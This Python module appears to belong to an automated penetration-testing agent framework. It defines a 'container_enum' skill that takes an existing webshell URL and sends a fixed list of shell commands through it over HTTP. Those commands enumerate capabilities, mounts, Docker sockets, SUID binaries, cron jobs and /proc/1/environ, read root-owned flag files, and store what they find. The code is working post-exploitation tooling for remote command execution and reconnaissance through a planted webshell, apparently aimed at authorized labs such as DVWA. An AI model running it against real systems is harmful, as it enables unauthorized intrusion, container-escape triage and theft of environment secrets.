#!/usr/bin/env python3
"""
Container audit skill.

Once a webshell exists, this walks the container boundary: capabilities,
mounts, sockets, devices, namespaces, writable root-owned paths and service
configuration.  Read-only, bounded, and useful for both privesc and escape
triage on authorized labs.
"""
from __future__ import annotations

from typing import Any, Dict, List, Optional
from urllib.parse import quote

from ..planner import Context, Skill
from ..protocol import Result
from ..skillpack import extract_flags

CHECKS: List[Dict[str, str]] = [
    {"label": "identity", "cmd": "id; hostname; uname -a; cat /etc/os-release 2>/dev/null | head -3"},
    {"label": "caps", "cmd": "grep -E '^(Uid|Gid|Cap|NoNewPrivs|Seccomp)' /proc/self/status; cat /proc/self/uid_map /proc/self/gid_map 2>&1"},
    {"label": "mounts", "cmd": "cat /proc/self/mountinfo | head -30"},
    {"label": "sockets", "cmd": "ls -la /run /var/run 2>&1 | head -60; find /run /var/run -name '*.sock' 2>/dev/null | head -20"},
    {"label": "devices", "cmd": "ls -la /dev | head -40; cat /proc/partitions 2>&1 | head"},
    {"label": "proc1", "cmd": "ls -la /proc/1 2>&1 | head -20; tr '\\0' '\\n' < /proc/1/environ 2>&1 | head -40"},
    {"label": "writable_root", "cmd": "find / -xdev -user root -writable 2>/dev/null | grep -vE '^/(proc|sys|dev|tmp|run)' | head -40"},
    {"label": "suid_caps", "cmd": "find / -xdev -perm -4000 -type f 2>/dev/null; echo ---CAPS---; getcap -r / 2>/dev/null"},
    {"id": "cron", "label": "cron", "cmd": "ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly 2>&1; cat /etc/cron.d/* 2>/dev/null | head -40; cat /etc/crontab 2>/dev/null"},
    {"label": "mysql_files", "cmd": "ls -la /var/lib/mysql 2>&1 | head -30; ls -la /var/lib/mysql/dvwa 2>&1 | head"},
    {"label": "docker", "cmd": "ls -la /var/run/docker.sock /run/docker.sock /run/podman/podman.sock 2>&1; ls -la /var/lib/containers 2>&1; cat /run/.containerenv 2>&1"},
    {"label": "cgroup", "cmd": "cat /proc/1/cgroup 2>&1; cat /proc/self/cgroup 2>&1; ls -la /sys/fs/cgroup 2>&1 | head"},
    {"label": "services", "cmd": "ps auxww 2>/dev/null | head -40"},
    {"label": "root_read", "cmd": "ls -la /root 2>&1; cat /root/flag.txt /root/root.txt 2>&1"},
]


class ContainerEnumSkill(Skill):
    name = "container_enum"
    description = "Audit the container boundary: capabilities, mounts, sockets, namespaces."
    max_steps = len(CHECKS)

    def __init__(self):
        self._i = 0

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if not ctx.fact("webshell_url") or self._i >= len(CHECKS):
            return None
        cmd = CHECKS[self._i]["cmd"]
        url = str(ctx.fact("webshell_url")) + quote(cmd)
        return {"tool": "http_get", "target": url, "params": {"url": url}}

    def observe(self, ctx: Context, result: Result) -> None:
        label = CHECKS[self._i]["label"] if self._i < len(CHECKS) else "unknown"
        self._i += 1
        if result.status != "success":
            return
        text = result.data.get("text", "") or ""
        ctx.set_fact(f"container_{label}", text[:2000], source=self.name)

        findings: List[str] = []
        if label == "caps":
            for line in text.splitlines():
                if line.startswith(("CapEff", "CapBnd", "NoNewPrivs", "Seccomp")):
                    findings.append(line.strip())
            if any("CapEff:\t0000000000000000" not in line and line.startswith("CapEff") and not line.endswith("0000") for line in text.splitlines()):
                findings.append("nonzero effective capabilities")
        if label == "sockets" and ".sock" in text:
            findings.append("unix sockets present")
        if label == "docker" and ("docker.sock" in text or "podman.sock" in text):
            findings.append("container runtime socket visible")
        if label == "proc1" and "Permission denied" not in text and "environ" not in text:
            findings.append("/proc/1/environ readable")
        if label == "writable_root" and text.strip():
            findings.append("root-owned writable paths")
        if label == "suid_caps" and "=" in text.split("---CAPS---")[-1]:
            findings.append("file capabilities present")
        if label == "mysql_files" and "dvwa" in text:
            findings.append("mysql data dir visible")

        if findings:
            ctx.validator.add(
                title=f"container: {label}",
                evidence="\n".join(findings) + "\n" + text[:800],
                proof_level=2,
            )
        flags = extract_flags(text)
        if flags:
            existing = list(ctx.fact("flags") or [])
            merged = sorted(set(existing) | set(flags))
            ctx.set_fact("flags", merged, source=self.name)
            ctx.set_fact("flag", merged[0], source=self.name)

    def done(self, ctx: Context) -> bool:
        return self._i >= len(CHECKS) or not ctx.fact("webshell_url") or bool(ctx.fact("flag"))
